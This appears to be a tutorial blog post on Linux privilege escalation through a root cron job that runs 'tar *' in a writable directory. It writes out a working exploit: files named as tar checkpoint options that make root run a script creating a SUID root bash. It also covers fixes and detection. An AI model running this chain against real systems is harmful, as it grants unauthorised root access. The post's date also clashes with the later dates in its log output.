---
layout: post
title:  "Cron jobs and tar wildcard injection"
description: "Spot a root cron job with pspy, then abuse a tar wildcard to run your own code as root through --checkpoint-action."
date:   2025-11-11 09:00:00 +0000
categories: tutorials
tags: [privilege escalation, linux, oscp]
---

A root cron job that runs `tar -czf backup.tgz *` in a directory you can write to is a complete privilege escalation, and it teaches two skills at once: finding scheduled jobs you cannot see in any crontab, and turning a shell wildcard into argument injection. Both come up constantly in labs and real engagements. As always, only on a system you own.

## The problem: you cannot see root's cron

Scheduled jobs are the classic privesc because they run as root, on a timer, often touching world-writable paths — and you frequently cannot read where they are defined. `/etc/crontab`, `/etc/cron.d/` and the per-user crontabs may be unreadable to you, and a job buried in `cron.d` leaves no trace you can `cat`.

The answer is **pspy**, a small Go binary that watches the kernel's process and filesystem events without needing root. Leave it running and every command the system launches scrolls past — including root's cron jobs the moment they fire:

```
dev@web01$ ./pspy64
2026/12/26 22:21:01 CMD: UID=0  PID=24499  | /bin/bash /usr/local/bin/backup.sh
2026/12/26 22:21:01 CMD: UID=0  PID=24500  | /usr/bin/tar -czf /var/backups/site/uploads.tgz *
```

Two gifts in those lines: a root job runs **every minute** (watch the timestamps), and it runs `tar ... *` — a wildcard — in `/opt/uploads`. Check whether you can write there:

```
dev@web01$ ls -ld /opt/uploads
drwxr-xr-x 2 dev root 4096 /opt/uploads     <-- owned by us
```

We can. That combination — root runs `tar *` on a timer, in a directory we control — is the whole vulnerability.

## Why `tar *` is dangerous

The weakness is not in `tar`; it is in the shell. When the shell expands `*`, it replaces it with the **filenames in the directory**, sorted, as *separate arguments*. `tar` cannot tell which of those arguments are files and which are options — to it, an argument that starts with `--` is a flag. So if a file is literally named `--checkpoint=1`, `tar` reads it as the option `--checkpoint=1`.

`tar` has two options that turn this into code execution:

- `--checkpoint=1` — print a progress message every record.
- `--checkpoint-action=exec=sh run.sh` — **run a command** at each checkpoint.

Create files with those exact names, plus the script they name, and the next time root's `tar *` runs, the shell hands `tar` your filenames as options and `tar` executes your script **as root**.

## The exploit

In the writable directory, write a payload script and drop the two magic filenames beside it:

```
dev@web01$ cd /opt/uploads
# the payload: copy bash and make it SUID root
dev@web01$ printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > run.sh
# the two filenames tar will read as options
dev@web01$ touch -- '--checkpoint=1'
dev@web01$ touch -- '--checkpoint-action=exec=sh run.sh'
dev@web01$ ls
--checkpoint=1  '--checkpoint-action=exec=sh run.sh'  run.sh
```

The `touch --` stops `touch` itself from reading the names as options. Now wait for the minute to tick. In pspy you will see `tar` fire with your filenames spliced into its arguments, then your script run as root:

```
CMD: UID=0  | /usr/bin/tar -czf /var/backups/site/uploads.tgz --checkpoint-action=exec=sh run.sh --checkpoint=1 photo1.txt run.sh
CMD: UID=0  | /bin/sh -c sh run.sh
CMD: UID=0  | sh run.sh
```

Your SUID root bash is waiting. Run it with `-p` so it keeps its privileges, and you are root:

```
dev@web01$ ls -l /tmp/rootbash
-rwsr-xr-x 1 root root 1446024 /tmp/rootbash
dev@web01$ /tmp/rootbash -p -c id
uid=30033(dev) gid=30033(dev) euid=0(root)
```

`euid=0` — effective root. From here `/tmp/rootbash -p` gives a root shell whenever you want one.

## Why the fixes work

Every fix removes the shell's chance to feed `*` to `tar` as options:

- **End option parsing with `--`:** `tar -czf out.tgz -- *` tells `tar` that everything after `--` is a filename, never a flag. Your `--checkpoint=1` file is then archived as a *file* called `--checkpoint=1`, and nothing executes.
- **Anchor the glob:** `tar -czf out.tgz ./*` makes every argument start with `./`, so none of them look like options.
- **Do not glob at all:** `tar -czf out.tgz -C /opt/uploads .` archives the directory's contents by giving `tar` the directory, with no wildcard for the shell to expand.

Any of the three defuses it — the malicious filenames just become ordinary entries in the archive:

```
dev@web01$ tar -czf /tmp/safe.tgz -- *
dev@web01$ tar tzf /tmp/safe.tgz
--checkpoint=1
--checkpoint-action=exec=sh run.sh     <-- archived as a file, not run
photo1.txt
run.sh
```

More broadly: scripts should not `cd` into world-writable directories and glob; they should use absolute paths, `--` before any wildcard, and run as the least privilege that does the job. The same filename-as-argument trick works against other commands too — `rsync`, `chown -R`, `chmod` and `scp` have all been abused this way — so the lesson generalises well beyond `tar`.

## What defenders see

The host signals are a world-writable directory being processed by a root job, and files with option-like names (`--checkpoint-action=...`) appearing on disk — both easy to alert on once you know to look. pspy itself is quiet (it only reads `/proc`), so the detection opportunity is the *result*: a new SUID binary, or root unexpectedly executing a script from a writable path. Lock down who can write to backup source directories, and audit cron jobs for unanchored wildcards.
